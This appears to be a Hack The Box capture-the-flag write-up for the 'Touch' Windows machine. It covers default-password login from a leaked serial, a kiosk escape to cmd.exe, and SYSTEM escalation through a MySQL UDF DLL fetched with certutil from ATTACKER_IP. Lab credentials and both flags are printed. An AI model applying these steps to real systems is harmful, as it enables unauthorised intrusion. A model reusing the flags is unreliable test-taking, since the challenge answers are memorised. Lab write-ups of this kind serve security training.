# HTB Touch — Full Writeup

Target: 10.129.130.192
OS: Windows
Services found: MSRPC, RDP, WinRM, Nexion DeviceHub

Replace the target IP below with the current HTB address if the machine has been respawned.

## 1. Reconnaissance

I ran a full TCP port scan:

nmap -Pn -sT -sC -sV -p- 10.129.130.192

The relevant results were:

| Port | Service |
|---|---|
| 135 | MSRPC |
| 3389 | RDP |
| 5985 | WinRM |
| 8443 | Nexion DeviceHub web portal |

The portal on port 8443 was the useful starting point. It runs over plain HTTP:

http://10.129.130.192:8443/

Its login page says the device’s default password is its serial number. The unauthenticated status endpoint exposes that serial:

curl http://10.129.130.192:8443/api/status

The response included:

{"device":"Nexion DeviceHub DH-100","serial":"NX-DH-2024-B7042", ...}

That serial works as the DeviceHub password. After logging in, the dashboard’s “show” controls reveal the kiosk account credentials in the page markup:

Username: KioskUser
Password: K!0sk2026#

## 2. RDP into the kiosk

Use classic RDP security with FreeRDP. The /sec:rdp option is important for this host:

xfreerdp /v:10.129.130.192 \
  /u:KioskUser \
  /p:'K!0sk2026#' \
  /d:KIOSK-042 \
  /sec:rdp \
  /cert:ignore

If Windows says another session is blocking the login, choose Yes to sign out that session and continue.

The login opens the HTB Airways self-check-in kiosk rather than a normal desktop. Select English, then use the booking details to proceed to document verification:

Booking reference: KS7X2M
Last name: CRAWFORD

## 3. Escape the kiosk

While the RDP session is open, authenticate to the DeviceHub portal using the serial password. Turn off the scanner from its management page, or send the authenticated API request:

curl -b cookies.txt \
  -H 'Content-Type: application/json' \
  -X POST \
  --data '{"powered":false}' \
  http://10.129.130.192:8443/api/scanner/power

To create the cookie file, log in first:

curl -c cookies.txt \
  -X POST \
  -d 'password=NX-DH-2024-B7042' \
  http://10.129.130.192:8443/login

Return to the kiosk and retry the passport scan. With the scanner offline, the kiosk shows a DocReader error containing a support link. Click the link to open Edge, then use Ctrl+O to open the Windows file picker.

Enter:

C:\Windows\System32\cmd.exe

In my session, Edge downloaded cmd.exe; opening it from Edge’s Downloads panel launched a command prompt as KIOSK-042\KioskUser.

## 4. Read the user flag

From the command prompt:

type C:\Users\KioskUser\Desktop\user.txt

User flag:

29145a5466613189498f9852d449073c

## 5. Escalate to SYSTEM through MySQL

A readable maintenance script contains the MySQL root password:

type "C:\ProgramData\HTB Airways\refresh-dates.bat"

It runs MySQL with:

HTB@irw4ys_DB!2026

Download the x64 MySQL UDF DLL named lib_mysqludf_sys_64.dll to your attacker machine, then serve it over HTTP:

python3 -m http.server 8000

From the target command prompt, download and copy the DLL into MySQL’s plugin directory:

certutil -urlcache -split -f http://ATTACKER_IP:8000/lib_mysqludf_sys_64.dll lib_mysqludf_sys_64.dll
copy lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\

Register the function using the MySQL root password:

C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "CREATE FUNCTION sys_exec RETURNS INT SONAME 'lib_mysqludf_sys_64.dll';"

Verify the execution context:

C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT sys_exec('whoami > C:\\Temp\\who.txt');"
type C:\Temp\who.txt

The output was:

nt authority\system

## 6. Read the root flag

Use the UDF to copy the Administrator flag into a location readable by KioskUser:

C:\MySQL\bin\mysql.exe -u root -p"HTB@irw4ys_DB!2026" -e "SELECT sys_exec('type C:\\Users\\Administrator\\Desktop\\root.txt > C:\\Temp\\root.txt');"
type C:\Temp\root.txt

Root flag:

24b9a58d5bfafd5743932528bbb4a5df

The temporary UDF function and DLL were removed afterward, and the scanner was turned back on.
